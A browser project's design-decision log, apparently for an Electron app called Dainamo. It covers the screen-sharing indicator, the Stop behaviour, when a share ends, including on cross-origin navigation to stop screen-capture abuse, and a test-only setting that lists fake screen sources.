### D-158 — While sharing: the indicator, Stop, and when a share ends (2026-12-03)

**Decision:** a share is counted per tab. It shows in two places:

- A bar above the page: "Sharing your screen / a window / a tab with `<origin>` · `<name>`",
  "Stopping reloads the page", and "Stop sharing".
- A badge on the tab.

A shared tab is marked too:

- a badge on it;
- when it is shown, a bar: "This tab is shared with `<origin>`", "Stopping reloads the
  sharing page", and Stop sharing, which stops the page that shares it.

A granted share calls `noteCaptureGranted` (the tab counts as in a call, D-066). A share
ends when:

- its page navigates (main-frame, cross-document), reloads or crashes;
- the tab closes;
- the user presses Stop sharing;
- the shared tab commits a main-frame navigation to another origin than it showed when
  shared.

**The shared tab's navigations.** Electron captures the whole webContents, across
navigations. The sharing site could open a popup, have it shared, then send it to the
user's mail or bank. So the share ends there, the same way Stop ends it. Navigations within
the same origin go on, as when presenting a multi-page slide deck. Ending on every
navigation was weighed against that and rejected.

**How a share ends.** Electron 45 has no API to stop a capture or to learn that one stopped.
Stop therefore reloads the sharing page, which ends every capture it holds; the share ends
when that navigation commits. The reload counts as the user's Leave: D-081's one-shot bypass
is set first, so the page's `beforeunload` cannot keep it with "Leave site?". The bar always
says that Stop reloads the page, at every width.

**Things that were tried or follow from this.**
Polling `webContents.isBeingCaptured()` on a shared tab was tried and dropped: it stayed
`true` after the page stopped its tracks. A page that stops its own tracks keeps the
indicator until it leaves or the user presses Stop. A sharing tab moved to another window
takes its bar with it.

**Why:** an indicator that may stay too long is safe. One that may disappear while capture
continues is not.

### D-159 — Testing screen sharing (2026-12-03)

**Decision:** `DAINAMO_E2E_SCREEN_SOURCES` exists for e2e tests only:

- `fake`: lists a fake screen and a fake window, and Dainamo's own windows. The fake
  window's title holds a bidi override. The fake ids (`screen:dainamo-fake:0`,
  `window:dainamo-fake:0`) belong to no OS source, so a dev run that shares one captures
  nothing real.
- `needed`: behaves as if macOS Screen Recording were off. Its System Settings button only
  logs.

It is honoured by unpackaged builds only. The packaged smoke test checks that a packaged app
logs `testSources: false` while it is set. The e2e tests share tabs for real and check that
the page gets a live track; a fake screen is only listed and never captured. No CI runner
captures a real screen or window.

**Why:** CI runners cannot capture screens, and a macOS runner would trigger the TCC prompt.
Tab capture runs in Chromium alone, so it exercises the full grant path on every OS.
